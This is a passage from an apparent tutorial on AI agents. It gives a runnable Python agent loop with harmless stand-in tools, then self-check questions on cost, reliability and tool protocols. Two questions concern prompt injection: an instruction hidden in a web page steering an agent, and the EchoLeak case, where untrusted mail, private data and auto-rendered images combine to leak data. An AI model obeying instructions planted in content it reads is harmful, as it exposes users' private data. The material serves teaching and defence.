| Later | [Self-Check Exercises]({{ '/exercises/' | relative_url }}) | Tiered questions on this topic — loop, costs, reliability, injection |

</details>

### Try it, then check yourself

This is a minimal, runnable illustration of the agent loop. A scripted stand-in plays the model so it runs offline; the code below is the worked trace above, as a program. Swap the stand-in for a real model call to see the real thing — a real‑model version of exactly this shape, one local model and one real HTTP tool, is [tool_call_loop](https://github.com/ratulb/tool_call_loop). Its boundary is explicit: the stand-in returns Python dicts, argument checking is only the try/except around dispatch, and there are no tool-call IDs, durable state or crash recovery — those are harness additions described above, not features of this teaching script.

```python
import json

def search(query):
    facts = {"eiffel tower completion year": "1889",
             "statue of liberty dedication year": "1886"}
    return facts.get(query.lower(), "no result")

def subtract(a, b):
    return a - b

TOOLS = {"search": search, "subtract": subtract}

def run_agent(llm, goal, max_steps=8):
    messages = [{"role": "user", "content": goal}]
    for _ in range(max_steps):
        reply = llm(messages)            # {"tool", "args"} or {"final"}
        messages.append({"role": "assistant", "content": json.dumps(reply)})
        if "final" in reply:
            return reply["final"], messages
        try:
            result = TOOLS[reply["tool"]](**reply["args"])
        except Exception as e:           # tell the model what went wrong
            result = f"error: {e}"
        messages.append({"role": "tool", "content": str(result)})
    return "stopped: step budget used up", messages

script = iter([
    {"tool": "search", "args": {"query": "Eiffel Tower completion year"}},
    {"tool": "search", "args": {"query": "Statue of Liberty dedication year"}},
    {"tool": "subtract", "args": {"a": 1889, "b": 1886}},
    {"final": "3 years."},
])
goal = ("How many years separate the Statue of Liberty's dedication "
        "from the Eiffel Tower's completion?")
answer, transcript = run_agent(lambda messages: next(script), goal)

print(answer)
for m in transcript:
    print(m["role"], "->", m["content"])
```

Then answer without looking back:

* What is the difference between a workflow and an agent? Name a task where a workflow is the better choice.
* Why does the model never actually run a tool? Who does?
* A run starts with 3,000 tokens and each step adds 1,000. How many tokens are read in total after 6 steps, and what does that show about cost?
* Per-step reliability is 97%. About how likely is a 20-step task to succeed with no recovery?
* Why can an instruction hidden in a web page steer an agent, in terms of how attention treats the context?
* In EchoLeak, which leg of the lethal trifecta would you remove first — private data in the same context as untrusted mail, or auto-rendered external images — and what does each cost?
* With 8 agent applications and 30 tools, how many adapters are needed with and without MCP?
* The program crashes after a tool has run but before the reply is sent. What must already be saved for a restart to finish the round without running the tool again — and what would happen if the crash came just before that saving?

### Sources

* Anthropic, [Building effective agents](https://www.anthropic.com/research/building-effective-agents)
* Anthropic, [How we built our multi-agent research system](https://www.anthropic.com/research/multi-agent-research-system)
* Yao et al., [ReAct: Synergizing Reasoning and Acting in Language Models](https://arxiv.org/abs/2210.03629) [Gist →]({{ '/extras/paper-gists/' | relative_url }}#yao2022)
* Simon Willison, [The lethal trifecta for AI agents](https://simonwillison.net/2025/jun/16/the-lethal-trifecta/)
* [Model Context Protocol](https://modelcontextprotocol.io), now under the Agentic AI Foundation at the Linux Foundation

